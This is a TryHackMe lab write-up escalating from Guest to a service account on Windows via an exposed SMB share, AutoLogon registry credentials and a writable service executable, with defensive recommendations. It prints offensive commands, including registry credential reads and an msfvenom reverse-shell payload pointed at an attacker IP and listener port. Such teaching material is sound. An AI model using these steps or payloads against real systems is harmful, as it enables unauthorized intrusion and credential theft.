# TryHackMe — Windows Jump
## Windows Privilege Escalation: From Guest Access to Service Account

**Platform:** TryHackMe  
**Room:** [Windows Jump](https://tryhackme.com/room/windowsjump)  
**Category:** Windows Privilege Escalation  
**Target OS:** Windows Server 2019  
**Author:** NUllVect00r

---

## 1. Introduction

Windows Jump is a hands-on Windows privilege escalation lab focused on identifying security misconfigurations and understanding how they can be chained to obtain access to higher-privileged accounts.

The assessment explores several common Windows security weaknesses:

- Guest-accessible SMB shares.
- Credentials exposed through shared files.
- Insecure Winlogon AutoLogon configuration.
- Weak permissions on Windows service executables.
- Writable scripts and scheduled-task investigation.

The objective is not simply to identify weaknesses, but to understand their security impact and verify whether each finding creates a genuine privilege escalation path.

### Recorded Privilege Progression

```text
Guest
  |
  v
thmuser
  |
  v
notadmin
  |
  v
svcadmin
  |
  v
SYSTEM (not confirmed in this write-up)
```

**Evidence note:** The first three account transitions were documented during the lab. The final SYSTEM escalation is not included as a confirmed result because the available evidence does not establish the complete execution path.

---

## 2. Reconnaissance and Service Enumeration

The first step was to identify exposed services and understand the target's attack surface.

Nmap was used to scan the target:

```bash
nmap -sC -sV -p- --min-rate 1000 <TARGET_IP>
```

### Command Breakdown

| Option | Description |
|---|---|
| `-sC` | Runs Nmap's default scripts. |
| `-sV` | Attempts to identify service versions. |
| `-p-` | Scans all TCP ports. |
| `--min-rate 1000` | Sets a minimum packet sending rate. |

The scan identified Windows-related services, including SMB, RPC/NetBIOS, and RDP.

SMB was particularly interesting because improperly configured shares can expose sensitive information or provide an initial access opportunity.

---

## 3. Initial Access — Guest to thmuser

### 3.1 SMB Share Enumeration

SMB shares were enumerated using NetExec with the Guest account and an empty password:

```bash
nxc smb <TARGET_IP> -u 'Guest' -p '' --shares
```

The enumeration revealed an accessible share named:

```text
Public
```

This indicated that guest-level access could be used to inspect shared resources.

### 3.2 Accessing the Public Share

The share was accessed using `smbclient`:

```bash
smbclient //<TARGET_IP>/Public -U 'Guest'
```

After connecting, the available files were listed:

```text
ls
```

A file named `welcome.txt` was found and downloaded:

```text
get welcome.txt
```

### 3.3 Credential Discovery

The downloaded file contained credentials associated with the `thmuser` account.

These credentials provided the information needed to establish an interactive session through RDP.

This demonstrated how sensitive information stored in an improperly protected shared directory can provide an initial foothold without exploiting a software vulnerability.

### 3.4 Verification

After logging in, the account context was checked:

```cmd
whoami
```

The first flag was retrieved from the `thmuser` desktop.

**Flag 1**

```text
THM{5mb_cr3d5_1n_th3_5h4r3}
```

**Security Impact:** Guest-accessible SMB shares can expose sensitive information and allow unauthorized users to obtain credentials.

**Defensive Recommendations:**
- Disable unnecessary Guest access.
- Restrict SMB share permissions.
- Never store passwords or sensitive information in publicly accessible shared directories.

---

## 4. Credential Discovery — thmuser to notadmin

### 4.1 Inspecting Winlogon Configuration

After obtaining access as `thmuser`, the next step was to inspect the Windows Winlogon registry configuration.

The following command was executed:

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

The AutoLogon configuration exposed credentials associated with the `notadmin` account, including the configured username and password.

### 4.2 Understanding the Misconfiguration

Windows AutoLogon allows a system to automatically authenticate a configured account.

However, credentials stored in an insecure registry configuration may be exposed to users who have sufficient access to inspect those values.

In this lab, the exposed configuration provided the information needed to authenticate as another account.

### 4.3 Switching User Context

The recovered credentials were used with the built-in `runas` utility:

```cmd
runas /user:PRIVESC\notadmin cmd.exe
```

The new command prompt was verified:

```cmd
whoami
```

Expected identity:

```text
PRIVESC\notadmin
```

The second flag was retrieved from the `notadmin` desktop.

**Flag 2**

```text
THM{w1nl0g0n_cr3ds_3xpo5ed}
```

**Security Impact:** Exposed AutoLogon credentials can allow users to authenticate as accounts with different permissions.

**Defensive Recommendations:**
- Avoid insecure credential storage.
- Review AutoLogon configuration.
- Restrict access to sensitive registry locations.
- Rotate credentials if exposure is suspected.

---

## 5. Service Misconfiguration — notadmin to svcadmin

Windows services are an important privilege escalation attack surface because they can execute under accounts with greater privileges than the currently logged-in user.

A service executable that can be modified by a lower-privileged account may create an opportunity to influence code executed by the service.

### 5.1 Enumerating Windows Services

The available services, executable paths, and service accounts were enumerated:

```cmd
wmic service get name,pathname,startname
```

The investigation identified a service named:

```text
THMSvc
```

Its configuration was inspected:

```cmd
sc.exe qc THMSvc
```

The service executable was located at:

```text
C:\Windows\THMSVC\svc.exe
```

### 5.2 Inspecting File Permissions

The executable permissions were checked:

```cmd
icacls C:\Windows\THMSVC\svc.exe
```

The output showed that `notadmin` had Full Control over the executable.

This was a significant security misconfiguration.

The service was configured to run under the `svcadmin` account. Therefore, the ability to modify its executable created an opportunity to influence code executed under that service account.

### 5.3 Understanding the Privilege Escalation Path

The issue involved two important conditions:

1. A lower-privileged account had excessive permissions over the service executable.
2. The service executed under a different account with greater privileges.

When Windows starts a service, its process runs under the configured service security context.

If an untrusted user can modify the executable launched by that service, the user may be able to influence the code executed under the service account.

### 5.4 Additional Enumeration

The service state was checked using:

```cmd
sc.exe query THMSvc
```

The service configuration was reviewed again:

```cmd
sc.exe qc THMSvc
```

The parent directory permissions were also inspected:

```cmd
icacls C:\Windows\THMSVC
```

Inspecting both the executable and its parent directory is important because directory permissions may also allow unauthorized replacement or modification of service files.

### 5.5 Lab Result

The service-permission weakness was used during the lab workflow to obtain a session as `svcadmin`.

The resulting identity was verified using:

```cmd
whoami
```

Expected identity:

```text
PRIVESC\svcadmin
```

The third flag was retrieved from the `svcadmin` desktop.

The exact flag value is not reproduced here because it is unavailable in the retained session evidence.

**Security Impact:** Writable service executables can allow lower-privileged users to influence processes running under more privileged service accounts.

**Defensive Recommendations:**
- Restrict service executable permissions.
- Restrict write access to service directories.
- Review service account privileges.
- Apply the principle of least privilege.

---

## 6. Scheduled-Task Investigation — svcadmin

After obtaining access as `svcadmin`, the next objective was to investigate possible paths toward higher privileges.

The investigation focused on writable scripts and scheduled tasks.

### 6.1 Identifying a Writable Script

The following file was identified:

```text
C:\Windows\Tasks\cleanup.bat
```

Its contents were inspected:

```bat
@echo off
del /Q /F "%TEMP%\*.tmp" 2>nul
```

The file permissions were checked:

```cmd
icacls C:\Windows\Tasks\cleanup.bat
```

The output showed that `svcadmin` had Modify permissions over the batch file.

At first glance, this appeared interesting because a writable script could potentially provide an escalation path if executed by a privileged process.

However, file permissions alone are not sufficient to establish exploitability.

The execution mechanism, trigger, and security context must also be verified.

### 6.2 Enumerating Scheduled Tasks

Scheduled tasks were enumerated:

```cmd
schtasks /query /fo LIST /v
```

The investigation identified a task named:

```text
CleanupTemporaryState
```

Its full task path was:

```text
\Microsoft\Windows\ApplicationData\CleanupTemporaryState
```

The task was inspected directly:

```cmd
schtasks /query /tn "\Microsoft\Windows\ApplicationData\CleanupTemporaryState" /fo LIST /v
```

### 6.3 Verifying the Actual Task Action

The recorded task action was:

```text
%windir%\system32\rundll32.exe Windows.Storage.ApplicationData.dll,CleanupTemporaryState
```

Additional PowerShell enumeration was also performed:

```powershell
Get-ScheduledTask |
    Where-Object { $_.TaskName -match 'CleanupTemporaryState' } |
    Select-Object TaskName, TaskPath, State, Actions
```

The results showed that the identified task invoked `rundll32.exe` rather than:

```text
C:\Windows\Tasks\cleanup.bat
```

### 6.4 Assessment of the Finding

Although `cleanup.bat` was writable by `svcadmin`, the available evidence did not establish that the identified scheduled task executed this file.

This distinction is important:

- A writable script is a potential security weakness.
- A privileged scheduled task is another potential attack surface.
- A confirmed escalation requires evidence connecting the writable script to privileged execution.

The recorded investigation did not establish that connection.

**Result:** The scheduled-task escalation remained unconfirmed. No SYSTEM-level access or final SYSTEM flag is claimed in this write-up.

**Security Lesson:** Always inspect the actual scheduled-task action, referenced executable, trigger, and execution identity. Never assume that a writable script is exploitable simply because a task with a similar name exists.

---

## 7. Network Setup and File Transfer Notes

The lab workflow also involved transferring files between Kali Linux and the Windows target.

The recorded environment used:

| Component | Recorded Value |
|---|---|
| Kali VPN IP | `192.168.192.6` |
| Existing Netcat listener | `8888` |
| Python HTTP server | `8081` |
| Payload listener port | `4448` |

These values are specific to the recorded lab session and may change when a new TryHackMe session starts.

### 7.1 Starting a Python HTTP Server

On Kali:

```bash
python3 -m http.server 8081
```

This made files in the current working directory available through HTTP.

### 7.2 Checking Connectivity from Windows

From the Windows target:

```powershell
Test-NetConnection 192.168.192.6 -Port 8081
```

The recorded output included:

```text
TcpTestSucceeded : True
```

This confirmed that the Windows target could reach the Kali HTTP server on the specified port.

### 7.3 Payload Generation

A Windows reverse-shell executable was generated during the lab workflow using `msfvenom`:

```bash
msfvenom -p windows/x64/shell_reverse_tcp \
LHOST=192.168.192.6 LPORT=4448 \
-f exe -o shell.exe
```

The recorded session confirms the payload-generation workflow, but does not establish that a SYSTEM shell successfully connected to the listener.

---

## 8. Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port scanning and service enumeration |
| NetExec | SMB share enumeration |
| smbclient | Accessing SMB shares |
| RDP Client | Interactive Windows access |
| Registry Query (`reg`) | Inspecting Winlogon configuration |
| runas | Starting a process under another account |
| WMIC | Enumerating Windows services |
| sc.exe | Inspecting service configuration and state |
| icacls | Reviewing file and directory permissions |
| schtasks | Scheduled-task enumeration |
| PowerShell | Additional Windows enumeration |
| Python HTTP Server | File transfer |
| Netcat | Listener setup |
| Metasploit / msfvenom | Payload generation during the lab workflow |
| WinPEAS | Windows privilege escalation enumeration |

---

## 9. Findings and Defensive Recommendations

| Finding | Security Impact | Recommendation |
|---|---|---|
| Guest-accessible SMB share | Unauthorized users may access sensitive files. | Disable unnecessary Guest access and restrict share permissions. |
| Credentials exposed in a shared file | Disclosed credentials may enable unauthorized account access. | Remove secrets from shared directories and rotate exposed credentials. |
| AutoLogon credentials exposed through Winlogon | Users with sufficient registry access may recover stored credentials. | Avoid insecure credential storage and review AutoLogon configuration. |
| Writable service executable | Lower-privileged users may influence code executed by a service account. | Restrict service binary and directory write permissions. |
| Writable batch file | A writable script may become dangerous if executed by a privileged process. | Review script permissions and verify execution paths. |
| Unverified scheduled-task relationship | Incorrect assumptions can lead to false privilege escalation claims. | Audit task actions, triggers, referenced files, and execution identities. |

---

## 10. Key Takeaways

1. **Enumerate before exploiting.** SMB shares and exposed services can reveal useful information about the target.
2. **Treat configuration files as sensitive.** Credentials can be exposed through registry settings and shared files.
3. **Understand service execution contexts.** A writable executable becomes especially dangerous when launched by a service running under another account.
4. **Inspect permissions carefully.** Both executable files and their parent directories matter.
5. **Validate scheduled-task execution paths.** A writable script is not automatically an exploitable scheduled task.
6. **Verify every privilege transition.** Use `whoami` and other evidence to distinguish confirmed access from assumptions.
7. **Document limitations honestly.** An unconfirmed escalation should never be presented as a successful compromise.

---

## Conclusion

Windows Jump demonstrates how multiple Windows configuration weaknesses can create opportunities for privilege escalation.

The assessment progressed from guest-level SMB access to the `thmuser`, `notadmin`, and `svcadmin` accounts through exposed credentials and insecure service executable permissions.

The final scheduled-task investigation provided an important lesson in evidence-based security testing: finding a writable file and a privileged task does not prove that the task executes that file.

A reliable penetration test must establish the complete execution path before reporting a successful privilege escalation.

This assessment highlights the importance of systematic enumeration, understanding Windows security contexts, validating misconfigurations, and documenting findings accurately.

---

**Disclaimer:** This write-up documents activity performed in an authorized TryHackMe lab environment for educational purposes. All techniques should only be tested against systems for which explicit authorization has been granted.
